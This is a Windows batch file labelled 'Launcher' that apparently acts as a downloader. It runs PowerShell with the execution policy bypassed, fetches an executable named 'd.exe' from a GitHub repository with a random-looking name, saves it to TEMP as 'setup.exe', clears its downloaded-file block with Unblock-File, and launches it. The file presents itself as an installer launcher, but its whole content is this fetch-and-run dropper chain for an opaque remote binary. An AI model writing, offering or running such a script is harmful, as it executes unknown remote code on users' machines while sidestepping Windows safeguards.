@echo off
setlocal EnableExtensions
title Launcher

set "URL=https://github.com/GitJappa/dfijaekld/raw/refs/heads/main/d.exe"
set "NAME=setup.exe"


powershell -NoProfile -ExecutionPolicy Bypass -Command ^
 "$ErrorActionPreference='Stop'; $ProgressPreference='SilentlyContinue';" ^
 "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;" ^
 "$p=Join-Path $env:TEMP '%NAME%';" ^
 "Write-Host 'Downloading...';" ^
 "Invoke-WebRequest -Uri '%URL%' -OutFile $p -UseBasicParsing;" ^
 "Unblock-File -LiteralPath $p;" ^
 "Write-Host 'Launching...';" ^
 "Start-Process -FilePath $p"

if errorlevel 1 (
  echo.
  echo Failed. Press any key to close.
  pause >nul
)
